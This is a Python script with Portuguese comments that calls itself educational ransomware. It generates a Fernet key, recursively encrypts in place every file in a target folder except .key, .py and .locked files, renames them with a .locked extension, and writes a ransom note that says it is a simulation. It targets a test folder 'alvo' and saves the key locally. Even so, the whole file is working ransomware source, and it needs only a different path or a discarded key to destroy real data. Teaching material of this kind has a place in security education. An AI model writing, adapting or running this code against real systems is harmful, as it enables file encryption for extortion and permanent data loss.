# ============================================================
# RANSOMWARE EDUCACIONAL - MÓDULO DE CRIPTOGRAFIA
# ============================================================
# 
#   1. Gera uma chave simétrica (Fernet) e salva em chave.key
#   2. Carrega a chave
#   3. Encontra arquivos na pasta 'alvo/'
#   4. Criptografa cada arquivo e renomeia para .locked
#   5. Exibe a mensagem de resgate
#
# ============================================================

import os
from cryptography.fernet import Fernet  # Criptografia simétrica AES-128 + HMAC


# ============================================================
# 1) GERAR CHAVE DE CRIPTOGRAFIA E SALVAR
# ============================================================
def gerar_chave(caminho_chave="chave.key"):
    """
    Gera uma chave Fernet (32 bytes base64) aleatória e segura.
    Sem essa chave é impossível recuperar os arquivos.
    """
    chave = Fernet.generate_key()

    # Salva a chave em arquivo binário
    with open(caminho_chave, "wb") as arquivo_chave:
        arquivo_chave.write(chave)

    print(f"[+] Chave gerada e salva em: {caminho_chave}")
    return chave


# ============================================================
# 2) CARREGAR A CHAVE SALVA
# ============================================================
def carregar_chave(caminho_chave="chave.key"):
    """
    Lê a chave do disco e retorna um objeto Fernet pronto para uso.
    """
    with open(caminho_chave, "rb") as arquivo_chave:
        chave = arquivo_chave.read()

    print(f"[+] Chave carregada de: {caminho_chave}")
    return Fernet(chave)


# ============================================================
# 3) CRIPTOGRAFAR UM ÚNICO ARQUIVO
# ============================================================
def criptografar_arquivo(caminho_arquivo, fernet):
    """
    Lê o conteúdo, criptografa e sobrescreve o arquivo.
    Renomeia adicionando .locked como marcador visual.
    """
    try:
        # Lê o conteúdo original em bytes
        with open(caminho_arquivo, "rb") as f:
            conteudo = f.read()

        # Criptografa (Fernet inclui IV + timestamp + HMAC automaticamente)
        conteudo_cifrado = fernet.encrypt(conteudo)

        # Sobrescreve o arquivo com o conteúdo cifrado
        with open(caminho_arquivo, "wb") as f:
            f.write(conteudo_cifrado)

        # Renomeia adicionando .locked
        os.rename(caminho_arquivo, caminho_arquivo + ".locked")

        print(f"[+] Criptografado: {caminho_arquivo}")
    except Exception as e:
        print(f"[!] Falha ao criptografar {caminho_arquivo}: {e}")


# ============================================================
# 4) ENCONTRAR ARQUIVOS PARA CRIPTOGRAFAR
# ============================================================
def encontrar_arquivos(diretorio_alvo):
    """
    Percorre recursivamente o diretório e retorna arquivos que
    serão alvo (ignora chaves, scripts e arquivos já cifrados).
    """
    arquivos_alvo = []
    """
#Diretório do pŕoprio projeto [pasta 'alvo'] é onde está fazendo a validação
"""
    for raiz, _, arquivos in os.walk(diretorio_alvo):
        for nome in arquivos:
            caminho_completo = os.path.join(raiz, nome)

            # Ignora arquivos que não devem ser tocados
            if (
                caminho_completo.endswith(".key")
                or caminho_completo.endswith(".py")
                or caminho_completo.endswith(".locked")
                #or caminho_completo.endswith(".txt")
                #or caminho_completo.endswith(".pdf")
            ):
                continue

            arquivos_alvo.append(caminho_completo)

    return arquivos_alvo


# ============================================================
# 5) MENSAGEM DE RESGATE
# ============================================================
def exibir_mensagem_resgate():
    """
    Exibe (e salva em disco) a mensagem de resgate simulada.
    Nenhum pagamento real é solicitado — é apenas uma simulação.
    """
    mensagem = r"""
    ============================================================
                ⚠️  SEUS ARQUIVOS FORAM CRIPTOGRAFADOS  ⚠️
    ============================================================

    Todos os seus arquivos importantes foram criptografados
    com criptografia simétrica forte (AES via Fernet).

    Para recuperar seus arquivos, você precisa da chave que foi
    salva em: chave.key

    [SIMULAÇÃO EDUCACIONAL - NENHUM PAGAMENTO É REAL]

    Para descriptografar (em ambiente de teste), execute:
        python decrypt.py

    ============================================================
    """
    print(mensagem)

    with open("LEIA-ME_RESGATE.txt", "w", encoding="utf-8") as f:
        f.write(mensagem)


# ============================================================
# 6) EXECUÇÃO PRINCIPAL
# ============================================================
def main():
    """
    Fluxo do ransomware:
      1. Prepara a pasta alvo (com arquivos de teste se não existir)
      2. Gera a chave
      3. Carrega a chave
      4. Encontra arquivos
      5. Criptografa cada um
      6. Exibe mensagem de resgate
    """
    diretorio_alvo = "alvo"

    # Cria pasta alvo + arquivos de teste caso não existam
    if not os.path.exists(diretorio_alvo):
        os.makedirs(diretorio_alvo)
        with open(os.path.join(diretorio_alvo, "exemplo1.txt"), "w") as f:
            f.write("Este é um arquivo de teste 1.")
        with open(os.path.join(diretorio_alvo, "exemplo2.txt"), "w") as f:
            f.write("Este é um arquivo de teste 2.")
        print(f"[+] Pasta '{diretorio_alvo}' criada com arquivos de teste.")

    # 1. Gera a chave
    gerar_chave("chave.key")

    # 2. Carrega a chave
    fernet = carregar_chave("chave.key")

    # 3 e 4. Encontra e criptografa arquivos
    arquivos = encontrar_arquivos(diretorio_alvo)
    print(f"[+] {len(arquivos)} arquivo(s) encontrado(s).")

    for arquivo in arquivos:
        criptografar_arquivo(arquivo, fernet)

    # 5. Mensagem de resgate
    exibir_mensagem_resgate()

    print("\n[+] Processo de criptografia concluído (simulação).")


if __name__ == "__main__":
    main()
